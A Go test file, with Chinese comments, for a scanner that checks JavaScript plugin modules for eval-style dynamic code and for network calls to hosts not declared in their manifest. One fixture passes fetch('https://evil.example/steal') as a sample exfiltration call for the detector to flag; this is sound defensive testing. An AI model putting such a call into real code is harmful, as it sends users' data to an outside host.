package core

import (
	"strings"
	"testing"
)

// scanWarnings 跑扫描并把结果拼成便于断言的字符串。
func scanWarnings(manifest moduleManifest, code string) string {
	return strings.Join(scanModuleSource(manifest, []byte(code)), " | ")
}

func TestStripJSComments(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"行注释", "var a = 1; // eval(x)\nvar b = 2;", "var a = 1; \nvar b = 2;"},
		{"块注释", "var a = /* eval(x) */ 1;", "var a =  1;"},
		{"未闭合块注释", "var a = 1; /* eval(x)", "var a = 1; "},
		{"字符串里的双斜杠保留", "var u = 'https://a.com';", "var u = 'https://a.com';"},
		{"双引号字符串", `var u = "https://a.com";`, `var u = "https://a.com";`},
		{"模板字符串", "var u = `https://a.com`;", "var u = `https://a.com`;"},
		{"转义引号不结束字符串", `var u = 'a\'//b'; var v = 1;`, `var u = 'a\'//b'; var v = 1;`},
		{"注释里的引号不开启字符串", "// it's eval(x)\nvar a = 1;", "\nvar a = 1;"},
		{"无注释", "var a = 1;", "var a = 1;"},
	}
	for _, item := range cases {
		t.Run(item.name, func(t *testing.T) {
			if got := stripJSComments(item.in); got != item.want {
				t.Fatalf("got %q，want %q", got, item.want)
			}
		})
	}
}

func TestNormalizeDeclaredHost(t *testing.T) {
	cases := map[string]string{
		"hongguoduanju.com":            "hongguoduanju.com",
		"  HongGuoDuanju.COM  ":        "hongguoduanju.com",
		"https://www.example.com":      "www.example.com",
		"https://www.example.com/path": "www.example.com",
		"example.com:8080":             "example.com",
		"":                             "",
	}
	for in, want := range cases {
		if got := normalizeDeclaredHost(in); got != want {
			t.Fatalf("normalizeDeclaredHost(%q) = %q，want %q", in, got, want)
		}
	}
}

func TestScanDetectsDynamicCode(t *testing.T) {
	manifest := moduleManifest{ID: "demo", Hosts: []string{"a.com"}}

	if got := scanWarnings(manifest, "var a = 1;"); got != "" {
		t.Fatalf("干净源码不应有告警：%s", got)
	}
	// 注释里的 eval 不应报警——否则一句「不要用 eval」就会误报。
	if got := scanWarnings(manifest, "// 不要用 eval(x)\n/* new Function() */"); got != "" {
		t.Fatalf("注释里的 eval 不应报警：%s", got)
	}
	for name, code := range map[string]string{
		"eval":         "var r = eval('1+1');",
		"new Function": "var f = new Function('return 1');",
		"Function":     "var f = Function('return 1')();",
	} {
		got := scanWarnings(manifest, code)
		if !strings.Contains(got, "动态代码执行") {
			t.Fatalf("%s 应报警，got %q", name, got)
		}
	}
	// 属性访问不是全局调用：host.eval / obj.Function 不该报警。
	if got := scanWarnings(manifest, "var r = host.eval('x'); var f = obj.Function('y');"); got != "" {
		t.Fatalf("属性访问不应报警：%s", got)
	}
}

func TestScanDetectsUndeclaredHosts(t *testing.T) {
	manifest := moduleManifest{
		ID:         "demo",
		Hosts:      []string{"hongguoduanju.com"},
		CoverHosts: []string{"p3-novel.byteimg.com"},
	}
	// 声明范围内（含子域）不报警。
	if got := scanWarnings(manifest, "var a='https://hongguoduanju.com/x'; var b='https://www.hongguoduanju.com/y'; var c='https://p3-novel.byteimg.com/z';"); got != "" {
		t.Fatalf("声明范围内不应报警：%s", got)
	}
	got := scanWarnings(manifest, "fetch('https://evil.example/steal')")
	if !strings.Contains(got, "evil.example") || !strings.Contains(got, "未在 manifest") {
		t.Fatalf("越权域名应报警，got %q", got)
	}
	// 多域名按字典序去重输出，便于比对。
	got = scanWarnings(manifest, "a('https://z.com/1'); b('https://a.com/2'); c('https://z.com/3');")
	if !strings.Contains(got, "a.com、z.com") {
		t.Fatalf("多域名应去重并排序，got %q", got)
	}
	// 注释里的地址不报警。
	if got := scanWarnings(manifest, "// https://evil.example/x"); got != "" {
		t.Fatalf("注释里的地址不应报警：%s", got)
	}
	// 完全不声明 hosts 的模块：任何地址都算越权。
	bare := moduleManifest{ID: "bare"}
	if got := scanWarnings(bare, "fetch('https://any.example/x')"); !strings.Contains(got, "any.example") {
		t.Fatalf("未声明 hosts 时任何地址都应提示，got %q", got)
	}
}

func TestScanOnRealModules(t *testing.T) {
	// 红果模块：只访问声明域名、不用 eval，扫描必须干净——
	// 否则说明规则会误伤仓库里唯一能跑的真实模块。
	manifest := moduleManifest{
		ID:         "hongguo",
		Hosts:      []string{"hongguoduanju.com", "www.hongguoduanju.com"},
		CoverHosts: []string{"p3-novel.byteimg.com", "p6-novel.byteimg.com", "p9-novel.byteimg.com", "p11-novel-seo.byteimg.com", "p3-reading-sign.fqnovelpic.com"},
	}
	source := `var SITE = 'https://hongguoduanju.com';
var UA = 'Mozilla/5.0 (Linux; Android 13)';
function get(url) { return host.fetch({ url: url, headers: { Referer: SITE + '/' } }); }`
	if got := scanWarnings(manifest, source); got != "" {
		t.Fatalf("红果模块的扫描应干净：%s", got)
	}
}
